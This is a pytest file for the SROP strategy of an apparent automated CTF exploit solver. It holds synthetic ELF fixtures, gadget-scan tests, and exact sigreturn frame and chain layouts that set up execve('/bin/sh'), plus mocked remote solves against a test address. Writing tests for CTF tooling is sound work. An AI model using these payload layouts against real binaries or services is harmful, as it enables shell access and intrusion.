"""Phase 40 SROP tests: frame layout pins, gadget scan, registry scoring, honest degradation."""

from __future__ import annotations

import ast
import json
from pathlib import Path

from triage_web.autopwn import registry
from triage_web.autopwn import strat_srop as ss
from triage_web.autopwn.runner import ProcResult
from triage_web.autopwn.strat_srop import (
    CS,
    EFLAGS,
    FRAME_SIZE,
    GREG_NAMES,
    NR_EXECVE,
    OFFSET_MIN,
    OFFSET_STEP,
    RT_SIGRETURN,
    SS,
    find_binsh,
    frame_offsets,
    greg_offset,
    is_pie,
    sigreturn_frame,
    solve_srop,
    srop_chain,
    srop_gadgets,
)

FLAG = "flag{srop_live_40}"
POP_RAX = 0x401000  # pop rax; ret (58 c3)
SYSCALL_RET = 0x401004  # syscall; ret (0f 05 c3)
BINSH = 0x402000


def _elf(binsh: bool = True, etype: int = 2, machine: int = 62) -> bytes:
    size = 0x300
    raw = bytearray(size)
    raw[0:4] = b"\x7fELF"
    raw[4] = 2
    raw[0x10:0x12] = etype.to_bytes(2, "little")
    raw[0x12:0x14] = machine.to_bytes(2, "little")
    raw[0x20:0x28] = (0x40).to_bytes(8, "little")
    raw[0x36:0x38] = (0x38).to_bytes(2, "little")
    raw[0x38:0x3A] = (2).to_bytes(2, "little")

    def phdr(ptype: int, flags: int, off: int, vaddr: int, filesz: int, memsz: int) -> bytes:
        return (
            ptype.to_bytes(4, "little")
            + flags.to_bytes(4, "little")
            + off.to_bytes(8, "little")
            + vaddr.to_bytes(8, "little")
            + vaddr.to_bytes(8, "little")
            + filesz.to_bytes(8, "little")
            + memsz.to_bytes(8, "little")
            + (0x1000).to_bytes(8, "little")
        )

    blob = b"\x58\xc3" + b"\x90\x90" + b"\x0f\x05\xc3" + b"\x90\x90"
    # exec segment spans 0x20 bytes like a small .text; blob sits at its start
    raw[0x40:0x78] = phdr(1, 5, 0x100, 0x401000, 0x20, 0x20)
    raw[0x78:0xB0] = phdr(1, 6, 0x200, 0x402000, 0x20, 0x40)
    raw[0x100 : 0x100 + len(blob)] = blob
    if binsh:
        raw[0x200:0x208] = b"/bin/sh\x00"
    return bytes(raw)


def _write(tmp_path: Path, raw: bytes, name: str = "fix") -> Path:
    target = tmp_path / name
    target.write_bytes(raw)
    return target


def _view(target: Path, **overrides: object) -> registry.StaticView:
    fields: dict = {
        "path": str(target),
        "fmt": "ELF",
        "arch": "x86_64",
        "bits": 64,
        "imports": frozenset(),
        "func_names": frozenset(),
        "strings_lc": "",
        "wins": (),
        "smc_reason": None,
        "gnu_stack": "rw",
    }
    fields.update(overrides)
    return registry.StaticView(**fields)


def _ctx(path: str, **over: object) -> registry.RunCtx:
    base = {"path": path, "flag_pattern": None, "remaining": 60.0}
    return registry.RunCtx(**{**base, **over})


def test_gregs_layout_matches_kernel_sigcontext_order():
    # glibc REG_* ordering: r8..r15, rdi, rsi, rbp, rbx, rdx, rax, rcx, rsp, rip,
    # eflags, csgsfs, err, trapno, oldmask, cr2; gregs[i] = rsp + 0x28 + 8*i.
    exp = {
        "r8": 0x28,
        "r9": 0x30,
        "r10": 0x38,
        "r11": 0x40,
        "r12": 0x48,
        "r13": 0x50,
        "r14": 0x58,
        "r15": 0x60,
        "rdi": 0x68,
        "rsi": 0x70,
        "rbp": 0x78,
        "rbx": 0x80,
        "rdx": 0x88,
        "rax": 0x90,
        "rcx": 0x98,
        "rsp": 0xA0,
        "rip": 0xA8,
        "eflags": 0xB0,
        "csgsfs": 0xB8,
        "err": 0xC0,
        "trapno": 0xC8,
        "oldmask": 0xD0,
        "cr2": 0xD8,
    }
    assert {n: greg_offset(i) for i, n in enumerate(GREG_NAMES)} == exp
    assert frame_offsets()["uc_flags"] == 0x00
    assert frame_offsets()["fpstate"] == 0xE0


def test_sigreturn_frame_pins_execve_values():
    frame = sigreturn_frame(BINSH, SYSCALL_RET)
    assert len(frame) == FRAME_SIZE  # 0xF0

    def q(off: int) -> int:
        return int.from_bytes(frame[off : off + 8], "little")

    assert q(0x68) == BINSH  # rdi -> /bin/sh
    assert q(0x70) == 0  # rsi = NULL
    assert q(0x88) == 0  # rdx = NULL
    assert q(0x90) == NR_EXECVE  # rax = 59 (execve)
    assert q(0xA0) == BINSH  # rsp points at /bin/sh per the phase spec
    assert q(0xA8) == SYSCALL_RET  # rip -> syscall; ret
    assert q(0xB0) == EFLAGS  # 0x202
    assert q(0xB8) == CS | (SS << 48)  # cs=0x33, ss=0x2b packed; gs=fs=0
    assert q(0xE0) == 0  # fpstate pointer: no FP restore
    assert frame[0xE8:] == b"\x00" * 8


def test_sigreturn_frame_rsp_override():
    frame = sigreturn_frame(0x1000, 0x2000, rsp=0xDEAD)
    assert int.from_bytes(frame[0xA0:0xA8], "little") == 0xDEAD


def test_srop_chain_places_frame_at_trigger_rsp():
    off = 40
    chain = srop_chain(off, BINSH, POP_RAX, SYSCALL_RET)
    assert chain[:off] == b"A" * off

    def q(i: int) -> int:
        return int.from_bytes(chain[i * 8 : i * 8 + 8], "little")

    assert q(off // 8) == POP_RAX  # ret lands on pop rax; ret
    assert q(off // 8 + 1) == RT_SIGRETURN  # popped into rax
    assert q(off // 8 + 2) == SYSCALL_RET  # ret lands on syscall; rsp now at frame[0]
    assert chain[off + 24 :] == sigreturn_frame(BINSH, SYSCALL_RET)
    assert len(chain) == off + 24 + FRAME_SIZE


def test_srop_gadgets_and_binsh_scan():
    raw = _elf()
    assert srop_gadgets(raw) == {"syscall_ret": SYSCALL_RET, "pop_rax": POP_RAX}
    assert find_binsh(raw) == BINSH
    assert is_pie(raw) is False


def test_srop_gadgets_mov_rax_15_fallback():
    raw = bytearray(_elf())
    raw[0x100:0x102] = b"\x90\x90"  # erase pop rax; ret
    raw[0x108:0x110] = b"\x48\xc7\xc0\x0f\x00\x00\x00\xc3"  # mov rax,15; ret
    gad = srop_gadgets(bytes(raw))
    assert gad["syscall_ret"] == SYSCALL_RET
    assert gad["mov_rax_15"] == 0x401008
    assert "pop_rax" not in gad


def test_srop_gadgets_empty_without_syscall_ret():
    raw = bytearray(_elf())
    raw[0x104:0x107] = b"\x90\x90\x90"
    assert srop_gadgets(bytes(raw)) == {}
    assert find_binsh(bytes(raw)) == BINSH


def test_is_pie_flags_et_dyn():
    assert is_pie(_elf(etype=3)) is True
    assert is_pie(_elf(etype=2)) is False


def test_score_srop_fires_with_binsh(tmp_path):
    target = _write(tmp_path, _elf())
    score, why = registry._score_srop(_view(target, imports=frozenset({"gets"})))
    assert score == 74
    assert "/bin/sh in image" in why
    assert "SROP" in why


def test_score_srop_without_binsh_ranks_below_ret2libc(tmp_path):
    target = _write(tmp_path, _elf(binsh=False))
    score, why = registry._score_srop(_view(target, imports=frozenset({"gets"})))
    assert score == 64
    assert score < 65  # honest: without /bin/sh the chain is not self-contained
    assert "staged into a writable page" in why


def test_score_srop_pie_penalty(tmp_path):
    target = _write(tmp_path, _elf(etype=3))
    score, why = registry._score_srop(_view(target, imports=frozenset({"gets"})))
    assert score == 68
    assert "leaked base" in why


def test_score_srop_requires_x86_64(tmp_path):
    target = _write(tmp_path, _elf())
    assert registry._score_srop(_view(target, arch="x86", imports=frozenset({"gets"}))) is None


def test_score_srop_requires_stack_control(tmp_path):
    target = _write(tmp_path, _elf())
    assert registry._score_srop(_view(target)) is None


def test_score_srop_defers_to_ret2win(tmp_path):
    target = _write(tmp_path, _elf())
    v = _view(target, imports=frozenset({"gets"}), wins=("win",))
    assert registry._score_srop(v) is None


def test_score_srop_none_without_gadgets(tmp_path):
    raw = bytearray(_elf())
    raw[0x104:0x107] = b"\x90\x90\x90"
    target = _write(tmp_path, bytes(raw))
    assert registry._score_srop(_view(target, imports=frozenset({"gets"}))) is None


def test_score_srop_none_for_unreadable_path():
    assert registry._score_srop(_view(Path("does_not_exist"))) is None


def test_plan_ranks_srop_above_leak_chains_when_win_absent(tmp_path):
    # memcpy is a BOF sink but not an input fn: keeps emulate/stdin_fuzz/gdb gating quiet.
    target = _write(tmp_path, _elf())
    plans = registry.plan(_view(target, imports=frozenset({"memcpy"})))
    idx = {p.name: i for i, p in enumerate(plans)}
    assert "srop" in idx
    assert "ret2win" not in idx  # srop and ret2win never compete: has_win gates both
    assert idx["srop"] < idx["stackcmp"]  # 74 > 70 with /bin/sh present


def test_plan_srop_below_stackcmp_without_binsh(tmp_path):
    target = _write(tmp_path, _elf(binsh=False))
    plans = registry.plan(_view(target, imports=frozenset({"memcpy"})))
    idx = {p.name: i for i, p in enumerate(plans)}
    assert idx["srop"] > idx["stackcmp"]  # 64 < 70: honest without a self-contained payload


def test_plan_prefers_ret2win_when_win_present(tmp_path):
    target = _write(tmp_path, _elf())
    plans = registry.plan(_view(target, imports=frozenset({"gets"}), wins=("win",)))
    names = [p.name for p in plans]
    assert "srop" not in names
    assert "ret2win" in names


def test_solve_srop_degrades_honestly_without_binsh(tmp_path):
    target = _write(tmp_path, _elf(binsh=False))
    r = solve_srop(str(target))
    assert not r.ok
    assert r.binsh_addr is None
    assert "stage it into a writable page" in r.reason
    assert r.frame_path  # skeleton dumped: failed solves return full recon
    meta = json.loads(Path(r.frame_path).read_text(encoding="utf-8"))
    assert meta["binsh_addr"] is None
    assert meta["gadgets"]["syscall_ret"] == SYSCALL_RET
    assert "note" in meta


def test_solve_srop_rejects_x86_machine(tmp_path):
    target = _write(tmp_path, _elf(machine=3))
    r = solve_srop(str(target))
    assert not r.ok
    assert "e_machine=3" in r.reason
    assert r.frame_path == ""


def test_solve_srop_reports_gadget_gap(tmp_path):
    raw = bytearray(_elf())
    raw[0x104:0x107] = b"\x90\x90\x90"  # erase syscall; ret
    target = _write(tmp_path, bytes(raw))
    r = solve_srop(str(target))
    assert not r.ok
    assert "no syscall;ret" in r.reason


def test_solve_srop_rejects_non_elf(tmp_path):
    target = tmp_path / "fix.bin"
    target.write_bytes(b"MZ\x90\x00")
    r = solve_srop(str(target))
    assert not r.ok
    assert "not an ELF target" in r.reason


def test_build_script_renders_valid_python_with_pinned_literals():
    script = ss._build_script(
        "/mnt/c/x/fix",
        "/mnt/c/x",
        r"flag\{",
        (POP_RAX, RT_SIGRETURN, SYSCALL_RET),
        sigreturn_frame(BINSH, SYSCALL_RET),
        60.0,
    )
    ast.parse(script)
    assert "EXE = '/mnt/c/x/fix'" in script
    assert "SROP-HIT" in script
    assert f"TRIGGER = [{POP_RAX}, {RT_SIGRETURN}, {SYSCALL_RET}]" in script
    assert sigreturn_frame(BINSH, SYSCALL_RET).hex()[:32] in script


def test_solve_srop_reports_flag_and_frame_dump(monkeypatch, tmp_path):
    target = _write(tmp_path, _elf())
    hit = json.dumps({"offset": 48, "flag": FLAG})
    stdout = b"prompt\n" + f"SROP-HIT {hit}\n".encode()

    def fake_run_script(src: str, **kwargs: object) -> ProcResult:
        assert "/fix" in src
        assert kwargs.get("timeout") == 90.0
        return ProcResult(returncode=0, stdout=stdout, stderr=b"", timed_out=False, seconds=1.0, cmd="fake")

    monkeypatch.setattr("triage_web.autopwn.strat_srop.run_script", fake_run_script)
    r = solve_srop(str(target), timeout=90.0)
    assert r.ok is True
    assert r.flag == FLAG
    assert r.binsh_addr == BINSH
    dumped = json.loads(Path(r.frame_path).read_text(encoding="utf-8"))
    assert dumped["offset"] == 48
    payload = bytes.fromhex(dumped["payload_hex"])
    assert payload[48:56] == POP_RAX.to_bytes(8, "little")
    assert payload[56:64] == RT_SIGRETURN.to_bytes(8, "little")
    assert payload[64:72] == SYSCALL_RET.to_bytes(8, "little")
    assert payload[72:] == sigreturn_frame(BINSH, SYSCALL_RET)
    frame = bytes.fromhex(dumped["frame_hex"])
    assert frame[0x68:0x70] == BINSH.to_bytes(8, "little")
    assert frame[0x90:0x98] == NR_EXECVE.to_bytes(8, "little")


def test_solve_srop_remote_reports_flag_and_offset(monkeypatch, tmp_path):
    target = _write(tmp_path, _elf())

    def fake_run_script(src: str, **kwargs: object) -> ProcResult:
        assert kwargs.get("net") == "full"
        return ProcResult(
            returncode=0,
            stdout=f"SROP-FLAG {FLAG}\nSROP-IDX 2\n".encode(),
            stderr=b"",
            timed_out=False,
            seconds=1.0,
            cmd="fake",
        )

    monkeypatch.setattr("triage_web.autopwn.strat_srop.run_script", fake_run_script)
    r = solve_srop(str(target), remote=("1.2.3.4", 9999), timeout=90.0)
    assert r.ok is True
    assert r.flag == FLAG
    dumped = json.loads(Path(r.frame_path).read_text(encoding="utf-8"))
    assert dumped["offset"] == OFFSET_MIN + 2 * OFFSET_STEP
    assert dumped["remote"] == "1.2.3.4:9999"
    payload = bytes.fromhex(dumped["payload_hex"])
    assert payload[OFFSET_MIN + 2 * OFFSET_STEP : OFFSET_MIN + 2 * OFFSET_STEP + 8] == POP_RAX.to_bytes(8, "little")


def test_solve_srop_remote_miss_keeps_recon(monkeypatch, tmp_path):
    target = _write(tmp_path, _elf())

    def fake_run_script(src: str, **kwargs: object) -> ProcResult:
        return ProcResult(returncode=0, stdout=b"SROP-MISS\n", stderr=b"", timed_out=False, seconds=1.0, cmd="fake")

    monkeypatch.setattr("triage_web.autopwn.strat_srop.run_script", fake_run_script)
    r = solve_srop(str(target), remote=("1.2.3.4", 9999), timeout=90.0)
    assert not r.ok
    assert r.flag is None
    assert "exhausted offsets" in r.reason
    assert r.gadgets["syscall_ret"] == SYSCALL_RET
    assert r.binsh_addr == BINSH


def test_run_srop_registry_path(tmp_path, monkeypatch):
    def fake_solve(path, **kw):
        return ss.SropResult(
            ok=True,
            flag="flag{srop}",
            reason="done",
            gadgets={"syscall_ret": SYSCALL_RET, "pop_rax": POP_RAX},
            binsh_addr=BINSH,
            frame_path="frame.json",
        )

    monkeypatch.setattr(ss, "solve_srop", fake_solve)
    att = registry.run_strategy("srop", _ctx(str(_write(tmp_path, _elf()))))
    assert att.strategy == "srop"
    assert att.ok
    assert att.flag == "flag{srop}"
    assert "gadgets=2" in att.detail
    assert "binsh=0x402000" in att.detail
    assert "frame=frame.json" in att.detail


def test_run_srop_registry_failure_keeps_recon(tmp_path, monkeypatch):
    def fake_solve(path, **kw):
        return ss.SropResult(
            ok=False,
            reason="remote: exhausted offsets with no flag; output tail: b''",
            gadgets={"syscall_ret": SYSCALL_RET, "pop_rax": POP_RAX},
            binsh_addr=BINSH,
            pie=True,
        )

    monkeypatch.setattr(ss, "solve_srop", fake_solve)
    att = registry.run_strategy("srop", _ctx(str(_write(tmp_path, _elf()))))
    assert not att.ok
    assert att.flag is None
    assert "exhausted offsets" in att.detail
    assert "gadgets=2" in att.detail  # recon survives the failure
